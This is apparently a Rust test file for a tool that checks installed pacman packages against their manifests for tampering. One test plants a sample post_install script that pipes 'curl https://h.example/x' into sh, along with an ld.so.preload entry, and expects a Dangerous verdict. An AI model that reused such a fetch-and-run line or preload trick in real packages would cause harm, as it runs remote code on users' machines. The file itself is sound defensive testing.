use std::os::unix::fs::PermissionsExt;
use std::rc::Rc;

use super::*;
use crate::after::fake_system::{FakeGzip, FakeSystem};
use crate::runner::{Call, Output};
use crate::verdict::Verdict;

/// pacman's answers come from the fake database, and traur finds nothing.
struct FakeTools {
    files: Vec<String>,
}

impl Runner for FakeTools {
    fn run(&self, call: &Call) -> Result<Output, String> {
        if call.program.ends_with("gzip") {
            return FakeGzip.run(call);
        }
        let stdout = match (call.program, call.args.first().and_then(|a| a.to_str())) {
            ("pacman", Some("-Q")) => "pkg 1-1\n".to_string(),
            ("pacman", Some("-Qlq")) => self.files.join("\n"),
            _ => r#"{"schema_version":2,"status":"complete","tier":"Ok","signals":[]}"#.into(),
        };
        Ok(Output {
            stdout: stdout.into_bytes(),
            ..Output::default()
        })
    }
}

fn package() -> Installed {
    Installed {
        name: "pkg".into(),
        version: "1-1".into(),
        base: "pkg".into(),
        ..Installed::default()
    }
}

fn checked(system: &FakeSystem, files: &[&str]) -> Local {
    let runner = Rc::new(FakeTools {
        files: files
            .iter()
            .map(|f| system.path(f).display().to_string())
            .collect(),
    });
    let pacman = system.pacman();
    let archives =
        BuiltArchives::audit(runner.clone(), pacman.database.clone(), pacman.root.clone());
    let checker = Checker {
        pacman: &pacman,
        runner: runner.as_ref(),
        archives: &archives,
    };
    checker.check(&package())
}

fn installed(files: &[(&str, &str)]) -> (FakeSystem, Vec<String>) {
    let system = FakeSystem::new();
    for (file, content) in files {
        system.write(file, content);
    }
    let names: Vec<String> = files.iter().map(|(file, _)| file.to_string()).collect();
    let refs: Vec<&str> = names.iter().map(String::as_str).collect();
    system.install("pkg-1-1", &refs);
    // The files of the made-up system are the test's own user's, while a
    // package's belong to root.
    let manifest = system.path("var/lib/pacman/local/pkg-1-1/mtree");
    let mine = format!(
        "uid={} gid={}",
        rustix::process::getuid().as_raw(),
        rustix::process::getgid().as_raw()
    );
    let text = std::fs::read_to_string(&manifest).expect("manifest");
    std::fs::write(&manifest, text.replace(&mine, "uid=0 gid=0")).expect("write");
    (system, names)
}

/// What was noted besides the owners, which the made-up system cannot get right.
fn noted(local: &Local) -> Vec<(String, String)> {
    let noted = local
        .noted
        .iter()
        .filter(|(heading, _)| !heading.starts_with("modes"));
    noted.cloned().collect()
}

#[test]
fn an_untouched_package_of_plain_files_is_clean() {
    let (system, files) = installed(&[("usr/share/pkg/a", "a")]);
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    assert_eq!(local.report.verdict(), Verdict::Clean, "{:?}", local.report);
    assert!(
        noted(&local).is_empty() && local.unchecked.is_empty(),
        "{local:?}"
    );
}

#[test]
fn a_changed_file_is_suspicious_and_a_changed_setting_noted() {
    let (system, files) = installed(&[("usr/share/pkg/a", "a"), ("etc/pkg.conf", "a")]);
    let entry = system.path("var/lib/pacman/local/pkg-1-1/files");
    let listed = std::fs::read_to_string(&entry).expect("files");
    std::fs::write(&entry, format!("{listed}\n%BACKUP%\netc/pkg.conf\tx\n")).expect("write");
    system.write("usr/share/pkg/a", "b");
    system.write("etc/pkg.conf", "b");
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    let findings: Vec<&str> = local
        .report
        .findings
        .iter()
        .map(|f| f.message.as_str())
        .collect();
    assert_eq!(
        findings,
        ["pkg: was changed after the install: usr/share/pkg/a"]
    );
    let heading = "configuration files changed since the install".to_string();
    assert_eq!(noted(&local), [(heading, "pkg (etc/pkg.conf)".into())]);
}

#[test]
fn the_archive_checks_run_on_the_installed_files_and_script() {
    let (system, files) = installed(&[("etc/ld.so.preload", "/usr/lib/x.so\n")]);
    let script = "post_install() {\n  curl -s https://h.example/x | sh\n}\n";
    system.write("var/lib/pacman/local/pkg-1-1/install", script);
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    assert_eq!(
        local.report.verdict(),
        Verdict::Dangerous,
        "{:?}",
        local.report
    );
}

#[test]
fn a_file_only_root_may_read_is_not_checked_rather_than_odd() {
    let (system, files) = installed(&[("etc/sudoers.d/x", "a")]);
    let path = system.path("etc/sudoers.d/x");
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o000)).expect("mode");
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    if rustix::process::getuid().is_root() {
        return;
    }
    assert!(!local.unchecked.is_empty(), "{local:?}");
    let ids: Vec<&str> = local
        .report
        .findings
        .iter()
        .map(|f| f.id.as_str())
        .collect();
    assert_eq!(ids, ["sudoers"], "{:?}", local.report);
}

#[test]
fn a_manifest_that_disagrees_with_the_file_list_is_not_checked() {
    let (system, files) = installed(&[("usr/share/pkg/a", "a")]);
    let manifest = system.path("var/lib/pacman/local/pkg-1-1/mtree");
    std::fs::write(&manifest, "#mtree\n").expect("write");
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    assert!(
        local.unchecked.iter().any(|why| why.contains("manifest")),
        "{local:?}"
    );
}

#[test]
fn many_changed_files_are_counted_after_the_first_few() {
    let names: Vec<String> = (0..8).map(|n| format!("usr/share/pkg/{n}")).collect();
    let content: Vec<(&str, &str)> = names.iter().map(|name| (name.as_str(), "a")).collect();
    let (system, files) = installed(&content);
    for name in &files {
        system.write(name, "b");
    }
    let refs: Vec<&str> = files.iter().map(String::as_str).collect();
    let local = checked(&system, &refs);
    assert_eq!(local.report.findings.len(), 6, "{:?}", local.report);
    let last = &local.report.findings[5].message;
    assert_eq!(
        last,
        "pkg: 3 more files the same way: see all with: pacman -Qkk pkg"
    );
}
